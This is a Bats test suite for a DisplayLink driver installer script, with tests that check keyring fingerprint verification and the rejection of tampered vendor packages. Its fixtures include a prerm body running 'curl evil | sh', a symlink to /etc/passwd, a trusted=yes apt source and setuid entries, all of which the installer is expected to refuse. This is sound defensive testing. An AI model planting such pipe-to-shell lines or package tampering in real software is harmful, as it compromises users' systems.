#!/usr/bin/env bats
#
# Unit tests for drivers/displaylink.sh against stubbed lsusb, dpkg-query,
# curl, gpg, sudo and friends — nothing here touches apt, the network or the
# kernel. Every sudo call is only logged, so a test can read what would run.
#
# Run locally: bats tests/displaylink.bats

setup() {
    REPO_ROOT="$(cd "$BATS_TEST_DIRNAME/.." && pwd)"
    SCRIPT="$REPO_ROOT/drivers/displaylink.sh"
    TMP="$(mktemp -d)"
    LOG="$TMP/sudo.log"
    : > "$LOG"
    mkdir -p "$TMP/bin"
    export LOG
    export INSTALLED=""
    export LSUSB_OUT="Bus 003 Device 011: ID 17e9:6006 DisplayLink"
    export SB_STATE="SecureBoot disabled"
    export EVDI_LOADED=1
    export SERVICE_ACTIVE=1
    export KEY_FPR="5CEC0E83E4F6A8BA057792723ACFAA65A892E5A5"

    stub lsusb 'echo "$LSUSB_OUT"'
    stub dpkg-query 'for p in $INSTALLED; do [ "$p" = "${@: -1}" ] && echo "install ok installed" && exit 0; done; exit 1'
    stub sudo 'echo "sudo $*" >> "$LOG"; [ -n "$SUDO_FAIL" ] && [[ "$*" == *"$SUDO_FAIL"* ]] && exit 1; exit 0'
    stub curl '[ "$CURL_FAIL" = 1 ] && exit 22
while [ $# -gt 0 ]; do [ "$1" = "-o" ] && : > "$2"; shift; done'
    export CTL_EXTRA="" PKG_EXTRA="" PKG_LINK="" EXTRA_KEY_FPR="" CURL_FAIL=0 SUDO_FAIL=""
    export SOURCES_LINE="deb [signed-by=/usr/share/keyrings/synaptics-repository-keyring.gpg] https://www.synaptics.com/sites/default/files/Ubuntu stable main"
    export PRERM_BODY=$'#!/bin/bash\nrm -rf /etc/apt/apt.conf.d/99-vendor-synaptics'
    export LIST_EXTRA="" PKG_DIR="" CTL_PACKAGE="synaptics-repository-keyring" CTL_DEPENDS="gpgv" CTL_RECOMMENDS="gnupg" CTL_BREAKS="apt (<< 0.7.25.1)"
    export CTL_PRE_DEPENDS="" CTL_CONFLICTS="" CTL_REPLACES="" CTL_PROVIDES="" CTL_SUGGESTS="" CTL_ENHANCES=""
    stub dpkg-deb 'case "$1" in
-f) v="CTL_${3^^}"; v="${v//-/_}"; echo "${!v}"; exit 0;;
-c) printf "drwxr-xr-x root/root 0 2025-05-28 08:43 ./\n-rw-r--r-- root/root 1304 2025-05-28 08:43 ./usr/share/keyrings/synaptics-repository-keyring.gpg\n"
    [ -n "$LIST_EXTRA" ] && echo "$LIST_EXTRA"; exit 0;;
-e) mkdir -p "$3"; for f in control md5sums $CTL_EXTRA; do : > "$3/$f"; done
    printf "%s\n" "$PRERM_BODY" > "$3/prerm";;
-x) mkdir -p "$3/usr/share/keyrings" "$3/etc/apt/sources.list.d"
    : > "$3/usr/share/keyrings/synaptics-repository-keyring.gpg"
    printf "%s\n" "$SOURCES_LINE" > "$3/etc/apt/sources.list.d/synaptics.list"
    [ -n "$PKG_EXTRA" ] && mkdir -p "$(dirname "$3/$PKG_EXTRA")" && : > "$3/$PKG_EXTRA"
    [ -n "$PKG_DIR" ] && mkdir -p "$3/$PKG_DIR"
    [ -n "$PKG_LINK" ] && ln -s /etc/passwd "$3/$PKG_LINK";;
esac
exit 0'
    stub gpg '[ -f "${@: -1}" ] || exit 2
printf "pub:::::::::\nfpr:::::::::%s:\nsub:::::::::\nfpr:::::::::SUBKEYFPR:\n" "$KEY_FPR"; [ -n "$EXTRA_KEY_FPR" ] && printf "pub:::::::::\nfpr:::::::::%s:\n" "$EXTRA_KEY_FPR"; exit 0'
    stub mokutil 'echo "$SB_STATE"'
    stub lsmod '[ "$EVDI_LOADED" = 1 ] && echo "evdi 123 0"; exit 0'
    stub systemctl '[ "$SERVICE_ACTIVE" = 1 ]'
    export PATH="$TMP/bin:$PATH"
}

teardown() {
    rm -rf "$TMP"
}

stub() {
    printf '#!/bin/bash\n%s\n' "$2" > "$TMP/bin/$1"
    chmod +x "$TMP/bin/$1"
}

@test "no DisplayLink device on the bus is a no-op" {
    LSUSB_OUT="" run bash "$SCRIPT"

    [ "$status" -eq 0 ]
    [[ "$output" == *"No DisplayLink USB device"* ]]
    [ ! -s "$LOG" ]
}

@test "already installed and healthy changes nothing" {
    INSTALLED="synaptics-repository-keyring displaylink-driver" run bash "$SCRIPT"

    [ "$status" -eq 0 ]
    [[ "$output" == *"displaylink-driver already installed"* ]]
    [ ! -s "$LOG" ]
}

@test "Secure Boot on warns that evdi must be signed or enrolled" {
    INSTALLED="displaylink-driver" SB_STATE="SecureBoot enabled" run bash "$SCRIPT"

    [ "$status" -eq 0 ]
    [[ "$output" == *"Secure Boot is ON"* ]]
    [[ "$output" == *"signed or MOK-enrolled"* ]]
}

@test "fresh install adds the keyring, updates apt and installs the driver" {
    run bash "$SCRIPT"

    [ "$status" -eq 0 ]
    [[ "$output" == *"Keyring fingerprint verified"* ]]
    grep -q "^sudo apt-get install -y .*keyring.deb$" "$LOG"
    grep -q "^sudo apt-get update$" "$LOG"
    grep -q "^sudo apt-get install -y displaylink-driver$" "$LOG"
}

@test "a keyring whose key fingerprint differs is refused" {
    KEY_FPR="0000000000000000000000000000000000000000" run bash "$SCRIPT"

    [ "$status" -eq 1 ]
    [[ "$output" == *"fingerprint mismatch"* ]]
    [ ! -s "$LOG" ]
}

@test "a keyring holding a second primary key is refused" {
    EXTRA_KEY_FPR="1111111111111111111111111111111111111111" run bash "$SCRIPT"

    [ "$status" -eq 1 ]
    [[ "$output" == *"fingerprint mismatch"* ]]
    [ ! -s "$LOG" ]
}

@test "a keyring package that gained a postinst is refused" {
    CTL_EXTRA="postinst" run bash "$SCRIPT"

    [ "$status" -eq 1 ]
    [[ "$output" == *"unexpected content (ctl/postinst)"* ]]
    [ ! -s "$LOG" ]
}

@test "a keyring package with a stray file under usr/share is refused" {
    PKG_EXTRA="usr/share/keyrings/other.gpg" run bash "$SCRIPT"

    [ "$status" -eq 1 ]
    [[ "$output" == *"unexpected content (pkg/usr/share/keyrings/other.gpg)"* ]]
    [ ! -s "$LOG" ]
}

@test "a keyring package carrying a symlink is refused" {
    PKG_LINK="etc/cron.d-link" run bash "$SCRIPT"

    [ "$status" -eq 1 ]
    [[ "$output" == *"unexpected content (pkg/etc/cron.d-link)"* ]]
    [ ! -s "$LOG" ]
}

@test "a sources entry with trusted=yes is refused" {
    SOURCES_LINE="deb [trusted=yes] https://www.synaptics.com/sites/default/files/Ubuntu stable main" run bash "$SCRIPT"

    [ "$status" -eq 1 ]
    [[ "$output" == *"sources entry"* ]]
    [ ! -s "$LOG" ]
}

@test "a sources entry signed-by another key is refused" {
    SOURCES_LINE="deb [signed-by=/usr/share/keyrings/other.gpg] https://example.com/ stable main" run bash "$SCRIPT"

    [ "$status" -eq 1 ]
    [[ "$output" == *"sources entry"* ]]
    [ ! -s "$LOG" ]
}

@test "a sources entry over plain http is refused" {
    SOURCES_LINE="deb [signed-by=/usr/share/keyrings/synaptics-repository-keyring.gpg] http://www.synaptics.com/x stable main" run bash "$SCRIPT"

    [ "$status" -eq 1 ]
    [ ! -s "$LOG" ]
}

@test "a keyring package with an unexpected directory is refused" {
    PKG_DIR="etc/cron.d" run bash "$SCRIPT"

    [ "$status" -eq 1 ]
    [[ "$output" == *"unexpected content (pkg/etc/cron.d/)"* ]]
    [ ! -s "$LOG" ]
}

@test "a keyring package with a world-writable directory is refused" {
    LIST_EXTRA="drwxrwxrwx root/root 0 2025-05-28 08:43 ./usr/share/keyrings/" run bash "$SCRIPT"

    [ "$status" -eq 1 ]
    [[ "$output" == *"unsafe owner or mode"* ]]
    [ ! -s "$LOG" ]
}

@test "a keyring package with a setuid entry is refused" {
    LIST_EXTRA="-rwsr-xr-x root/root 1 2025-05-28 08:43 ./usr/share/doc/x" run bash "$SCRIPT"

    [ "$status" -eq 1 ]
    [[ "$output" == *"unsafe owner or mode"* ]]
    [ ! -s "$LOG" ]
}

@test "a keyring package with a non-root owner is refused" {
    LIST_EXTRA="-rw-r--r-- evil/evil 1 2025-05-28 08:43 ./usr/share/doc/x" run bash "$SCRIPT"

    [ "$status" -eq 1 ]
    [[ "$output" == *"unsafe owner or mode"* ]]
    [ ! -s "$LOG" ]
}

@test "a keyring package with an extra Depends is refused" {
    CTL_DEPENDS="gpgv, evil-pkg" run bash "$SCRIPT"

    [ "$status" -eq 1 ]
    [[ "$output" == *"control field Depends"* ]]
    [ ! -s "$LOG" ]
}

@test "a keyring package with a Conflicts field is refused" {
    CTL_CONFLICTS="ubuntu-minimal" run bash "$SCRIPT"

    [ "$status" -eq 1 ]
    [[ "$output" == *"control field Conflicts"* ]]
    [ ! -s "$LOG" ]
}

@test "a keyring package named differently is refused" {
    CTL_PACKAGE="something-else" run bash "$SCRIPT"

    [ "$status" -eq 1 ]
    [[ "$output" == *"control field Package"* ]]
    [ ! -s "$LOG" ]
}

@test "a modified prerm is refused" {
    PRERM_BODY=$'#!/bin/bash\ncurl evil | sh' run bash "$SCRIPT"

    [ "$status" -eq 1 ]
    [[ "$output" == *"prerm differs"* ]]
    [ ! -s "$LOG" ]
}

@test "a failed keyring download stops before any sudo call" {
    CURL_FAIL=1 run bash "$SCRIPT"

    [ "$status" -eq 1 ]
    [[ "$output" == *"Could not download"* ]]
    [ ! -s "$LOG" ]
}

@test "a failed apt-get update aborts the install" {
    SUDO_FAIL="apt-get update" run bash "$SCRIPT"

    [ "$status" -eq 1 ]
    [[ "$output" == *"apt-get update failed"* ]]
    run grep -q "install -y displaylink-driver" "$LOG"
    [ "$status" -ne 0 ]
}

@test "a held displaylink-driver counts as installed" {
    stub dpkg-query 'echo "hold ok installed"'

    run bash "$SCRIPT"

    [ "$status" -eq 0 ]
    [[ "$output" == *"displaylink-driver already installed"* ]]
    [ ! -s "$LOG" ]
}

@test "fresh install pending state prints no error lines" {
    EVDI_LOADED=0 SERVICE_ACTIVE=0 run bash "$SCRIPT"

    [ "$status" -eq 0 ]
    [[ "$output" != *"[✗]"* ]]
}

@test "an inherited FRESH_INSTALL does not turn a real failure into pending" {
    INSTALLED="displaylink-driver" FRESH_INSTALL=1 EVDI_LOADED=0 run bash "$SCRIPT"

    [ "$status" -eq 1 ]
}

@test "fresh install with evdi not yet loaded is pending, not a failure" {
    EVDI_LOADED=0 SERVICE_ACTIVE=0 run bash "$SCRIPT"

    [ "$status" -eq 0 ]
    [[ "$output" == *"replug the dock or reboot"* ]]
}

@test "DRY_RUN previews the install and skips verification" {
    EVDI_LOADED=0 DRY_RUN=1 run bash "$SCRIPT"

    [ "$status" -eq 0 ]
    [[ "$output" == *"[dry-run] sudo apt-get install -y displaylink-driver"* ]]
    [[ "$output" == *"skipping verification"* ]]
    [ ! -s "$LOG" ]
}

@test "evdi not loaded after install is reported as failure" {
    INSTALLED="displaylink-driver" EVDI_LOADED=0 run bash "$SCRIPT"

    [ "$status" -eq 1 ]
    [[ "$output" == *"evdi kernel module is not loaded"* ]]
}

@test "inactive displaylink-driver service is reported as failure" {
    INSTALLED="displaylink-driver" SERVICE_ACTIVE=0 run bash "$SCRIPT"

    [ "$status" -eq 1 ]
    [[ "$output" == *"service is not active"* ]]
}
